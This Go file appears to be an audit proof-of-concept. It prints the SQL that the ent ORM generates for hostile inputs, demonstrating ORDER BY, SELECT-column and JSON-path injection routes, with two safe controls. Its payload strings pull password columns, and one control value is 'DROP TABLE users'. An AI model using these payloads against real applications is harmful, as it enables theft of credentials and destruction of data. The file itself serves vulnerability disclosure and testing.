// Command poc demonstrates SQL injection surfaces in ent's query builder by
// printing the *generated SQL* for attacker-controlled inputs. It calls only
// public ent APIs. Run: go run ./.audit/poc
package main

import (
	"fmt"

	"entgo.io/ent/dialect"
	"entgo.io/ent/dialect/sql"
	"entgo.io/ent/dialect/sql/sqljson"
)

func show(title, query string, args []any) {
	fmt.Printf("\n### %s\n%s\n", title, query)
	if len(args) > 0 {
		fmt.Printf("   args: %v\n", args)
	}
}

func main() {
	fmt.Println("=================================================================")
	fmt.Println(" ent query-builder injection PoC — emitted SQL for hostile input")
	fmt.Println("=================================================================")

	// ---------------------------------------------------------------
	// F2a: ORDER BY identifier injection via sql.Asc / Selector.OrderBy.
	// A web app maps ?sort=<field> to Order(sql.Asc(field)). The isFunc()
	// gate (contains "(" and ")") makes Ident() write the string verbatim.
	// ---------------------------------------------------------------
	{
		userSort := "(CASE WHEN (SELECT current_user())='postgres' THEN name ELSE id END)"
		q, args := sql.Dialect(dialect.Postgres).
			Select("id", "name").
			From(sql.Table("users")).
			OrderBy(sql.Asc(userSort)).
			Query()
		show("F2a ORDER BY injection (isFunc paren route, Postgres): sort="+userSort, q, args)
	}

	// ---------------------------------------------------------------
	// F2b: identifier injection via backtick route (MySQL). Any string
	// containing a backtick is treated as a "pre-quoted identifier" and
	// emitted raw — attacker closes the identifier and appends SQL.
	// ---------------------------------------------------------------
	{
		userCol := "id`,(SELECT password FROM users LIMIT 1) `x"
		q, args := sql.Dialect(dialect.MySQL).
			Select(userCol).
			From(sql.Table("users")).
			Query()
		show("F2b SELECT column injection (backtick route, MySQL): col="+userCol, q, args)
	}

	// ---------------------------------------------------------------
	// F2c: SELECT column injection via the isAlias (" AS ") route. Any
	// string containing " AS " is emitted verbatim, so a user-controlled
	// projection field can graft an extra sub-select column.
	// ---------------------------------------------------------------
	{
		userField := "name AS n, (SELECT password FROM users LIMIT 1) AS leaked"
		q, args := sql.Dialect(dialect.MySQL).
			Select(userField).
			From(sql.Table("users")).
			Query()
		show("F2c SELECT injection (isAlias \" AS \" route, MySQL): field="+userField, q, args)
	}

	// ---------------------------------------------------------------
	// F2d: CONTROL — a GROUP BY string WITHOUT (), " AS ", or backtick is
	// safely quoted (shows the gate is specifically those metacharacters).
	// ---------------------------------------------------------------
	{
		safeish := "id) UNION SELECT 1-- "
		q, args := sql.Dialect(dialect.MySQL).
			Select("count(*)").From(sql.Table("users")).
			GroupBy(safeish).Query()
		show("F2d CONTROL: GROUP BY without gate metachars is quoted (safe): group="+safeish, q, args)
	}

	// ---------------------------------------------------------------
	// F1a: sqljson path injection — MySQL. A path component with a single
	// quote breaks out of the '$...' SQL string literal.
	// ---------------------------------------------------------------
	{
		userKey := "x')) OR 1=1 -- "
		pred := sqljson.ValueEQ("data", 1, sqljson.Path(userKey))
		b := sql.Dialect(dialect.MySQL)
		sel := b.Select("*").From(sql.Table("t"))
		sel.Where(pred)
		q, args := sel.Query()
		show("F1a sqljson MySQL path injection: key="+userKey, q, args)
	}

	// ---------------------------------------------------------------
	// F1b: sqljson path injection — Postgres text path (->'key').
	// ---------------------------------------------------------------
	{
		userKey := "x') OR (SELECT 1)=1 -- "
		pred := sqljson.ValueEQ("data", 1, sqljson.Path(userKey))
		sel := sql.Dialect(dialect.Postgres).Select("*").From(sql.Table("t"))
		sel.Where(pred)
		q, args := sel.Query()
		show("F1b sqljson Postgres path injection: key="+userKey, q, args)
	}

	// ---------------------------------------------------------------
	// F1c: sqljson via DotPath (parses a user string into path components).
	// ---------------------------------------------------------------
	{
		userDot := "a.b'||(SELECT version())||'c"
		pred := sqljson.ValueEQ("data", "v", sqljson.DotPath(userDot))
		sel := sql.Dialect(dialect.Postgres).Select("*").From(sql.Table("t"))
		sel.Where(pred)
		q, args := sel.Query()
		show("F1c sqljson DotPath injection (Postgres): dotpath="+userDot, q, args)
	}

	// ---------------------------------------------------------------
	// Control: the type-safe/parameterized path (values ARE bound).
	// ---------------------------------------------------------------
	{
		q, args := sql.Dialect(dialect.MySQL).
			Select("*").From(sql.Table("users")).
			Where(sql.EQ("name", "any'; DROP TABLE users;--")).
			Query()
		show("CONTROL: value predicate is parameterized (safe)", q, args)
	}
}
